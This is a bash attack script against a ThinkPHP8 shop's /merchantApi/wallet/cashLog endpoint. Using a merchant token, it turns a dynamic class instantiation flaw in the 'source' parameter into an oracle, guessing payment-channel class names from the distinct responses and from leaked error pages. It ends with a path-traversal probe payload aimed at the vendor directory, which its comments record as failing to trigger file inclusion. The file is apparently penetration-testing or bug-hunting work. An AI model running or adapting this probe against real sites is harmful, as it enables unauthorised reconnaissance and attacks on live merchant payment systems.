#!/usr/bin/env bash
# ThinkPHP8 商城 /merchantApi/wallet/cashLog —— source 动态类实例化 oracle
# 用法: ./tp8_cashlog_cls_oracle.sh https://<TARGET> <MERCHANT_TOKEN> [候选名...]
# 判据:
#   200 + JSON 列表                                  -> 类存在且接入提现日志
#   200 + {"msg":"支付渠道API不支持提现日志"}         -> 类存在，未接入该能力
#   500 + <h1>Class "\app\payApi\controller\X" not found</h1> -> 类不存在（异常页原文泄露命名空间）
set -u
T="${1:-https://<TARGET>}"; TK="${2:-<REDACTED>}"; shift 2 2>/dev/null || true
CAND=("${@:-}")
if [ ${#CAND[@]} -eq 0 ]; then
  CAND=(Platform Deposit Pay Custom Operate Shoufutong Zhifutong alipay wechat wxpay)
fi

EP="$T/merchantApi/wallet/cashLog"
probe() {
  local name="$1"
  local out code size
  out=$(curl -s --noproxy '*' -w '\n__STAT__%{http_code} %{size_download}' \
        -X POST "$EP" \
        -H 'Content-Type: application/json' \
        -H "Merchant-Token: $TK" \
        --data-raw "{\"source\":\"$name\",\"current\":1,\"pageSize\":10}" 2>&1)
  code=$(printf '%s' "$out" | sed -n 's/.*__STAT__\([0-9]*\) \([0-9]*\).*/\1/p')
  size=$(printf '%s' "$out" | sed -n 's/.*__STAT__\([0-9]*\) \([0-9]*\).*/\2/p')
  local body; body=$(printf '%s' "$out" | sed 's/\n__STAT__.*//' | tr -d '\n' | cut -c1-160)
  printf '%-14s %s %-6s %s\n' "$name" "$code" "$size" "$body"
  sleep 1
}

echo "== 基线 =="; probe Platform
echo "== 候选 =="
for c in "${CAND[@]}"; do probe "$c"; done

# --- 负结论复现：路径穿越不进 autoload，不会触发文件包含 ---
echo "== traversal canary（预期仍为 Class not found，无 Cannot declare class） =="
probe '..\..\..\vendor\topthink\framework\src\think\App'